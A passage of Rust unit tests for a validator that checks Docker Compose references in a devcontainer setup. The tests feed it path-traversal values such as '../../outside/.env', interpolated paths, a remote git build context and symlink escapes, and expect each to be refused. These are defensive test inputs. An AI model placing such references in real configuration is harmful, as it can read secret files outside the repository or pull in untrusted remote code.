                "services: {app: {env_file: ../../outside/.env}}",
                "../../outside/.env",
                "escapes the repository",
            ),
            (
                "services: {app: {env_file: ../.env}}",
                "../.env",
                "parent traversal",
            ),
            (
                "services: {app: {env_file: '${ENV_FILE}'}}",
                "${ENV_FILE}",
                "uses variable interpolation",
            ),
            (
                "services: {app: {build: {context: 'https://example.com/r.git'}}}",
                "https://example.com/r.git",
                "is a remote build context",
            ),
        ] {
            let error = compose_file_references(&config_dir, &config_dir, yaml).unwrap_err();
            assert!(error.contains(reference), "{error}");
            assert!(error.contains(reason), "{error}");
        }
    }

    #[test]
    fn compose_file_references_collects_include_maps_and_ignores_inline_dockerfiles() {
        let dir = tempfile::tempdir().unwrap();
        let config_dir = dir.path().canonicalize().unwrap().join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        let refs = compose_file_references(
            &config_dir,
            &config_dir,
            "services:\n  app:\n    build:\n      dockerfile_inline: 'FROM scratch'\ninclude:\n  - path: [one.yml, two.yml]\n    env_file:\n      - path: extra.env\n        required: false\n",
        )
        .unwrap();
        assert_eq!(
            refs,
            vec![
                ComposeReference {
                    kind: ComposeReferenceKind::EnvFile,
                    path: config_dir.join("extra.env"),
                    required: false,
                },
                ComposeReference {
                    kind: ComposeReferenceKind::Include,
                    path: config_dir.join("one.yml"),
                    required: true,
                },
                ComposeReference {
                    kind: ComposeReferenceKind::Include,
                    path: config_dir.join("two.yml"),
                    required: true,
                },
            ]
        );
    }

    #[test]
    fn compose_file_references_refuses_malformed_reference_shapes() {
        let dir = tempfile::tempdir().unwrap();
        let config_dir = dir.path().canonicalize().unwrap().join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        for yaml in [
            "services: {app: {env_file: 3}}",
            "services: {app: {env_file: [3]}}",
            "services: {app: {env_file: [{required: false}]}}",
            "services: {app: {build: 3}}",
            "services: {app: {build: {context: 3}}}",
            "services: {app: {build: {dockerfile: [x]}}}",
            "services: {app: {extends: {file: []}}}",
            "include: {}",
            "include: [{}]",
            "include: [{path: true}]",
            "include: [{path: [valid.yml, 3]}]",
        ] {
            assert!(
                compose_file_references(&config_dir, &config_dir, yaml).is_err(),
                "accepted malformed Compose reference shape: {yaml}"
            );
        }
        assert!(
            compose_file_references(
                &config_dir,
                &config_dir,
                "services: {app: {extends: {service: base}}}"
            )
            .unwrap()
            .is_empty()
        );
    }

    #[test]
    fn compose_file_references_of_a_file_without_services_is_empty() {
        let dir = tempfile::tempdir().unwrap();
        let config_dir = dir.path().canonicalize().unwrap().join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        assert!(
            compose_file_references(&config_dir, &config_dir, "{}")
                .unwrap()
                .is_empty()
        );
        assert!(
            compose_file_references(&config_dir, &config_dir, "services: {}")
                .unwrap()
                .is_empty()
        );
    }

    #[test]
    fn compose_file_references_refuses_invalid_yaml() {
        let dir = tempfile::tempdir().unwrap();
        let config_dir = dir.path().canonicalize().unwrap().join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        let error = compose_file_references(&config_dir, &config_dir, "services: [").unwrap_err();
        assert!(error.contains("is not a valid Compose file"), "{error}");
        let error =
            compose_file_references(&config_dir, &config_dir, "- scalar top level").unwrap_err();
        assert!(error.contains("is not a valid Compose file"), "{error}");
    }

    #[test]
    fn compose_file_references_refuses_a_compose_directory_symlinked_outside_repository() {
        let dir = tempfile::tempdir().unwrap();
        let config_dir = dir.path().canonicalize().unwrap().join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        let outside = crate::testenv::symlinked_tempdir();
        if outside.path() == outside.real_path() {
            return;
        }
        let error = compose_file_references(
            &config_dir,
            outside.path(),
            "services: {app: {env_file: .env}}",
        )
        .unwrap_err();
        assert!(
            error.contains("escapes the repository through a symlink"),
            "{error}"
        );
    }

    #[test]
    fn compose_file_references_refuses_a_reference_symlinked_outside_repository() {
        let dir = tempfile::tempdir().unwrap();
        let config_dir = dir.path().canonicalize().unwrap().join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        let outside = crate::testenv::symlinked_tempdir();
        if outside.path() == outside.real_path() {
            return;
        }
        let resolved = outside.path().join("referenced.env");
        let error =
            check_compose_containment(&config_dir, &resolved, "referenced.env").unwrap_err();
        assert!(
            error.contains("escapes the repository through a symlink"),
            "{error}"
        );
    }

    #[test]
    fn compose_file_references_refuses_to_verify_a_missing_compose_directory() {
        let dir = tempfile::tempdir().unwrap();
        let config_dir = dir.path().canonicalize().unwrap().join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        let missing_dir = config_dir.join("nope");
        let error = compose_file_references(
            &config_dir,
            &missing_dir,
            "services: {app: {env_file: .env}}",
        )
        .unwrap_err();
        assert!(
            error.contains("cannot verify repository containment"),
            "{error}"
        );
    }
}
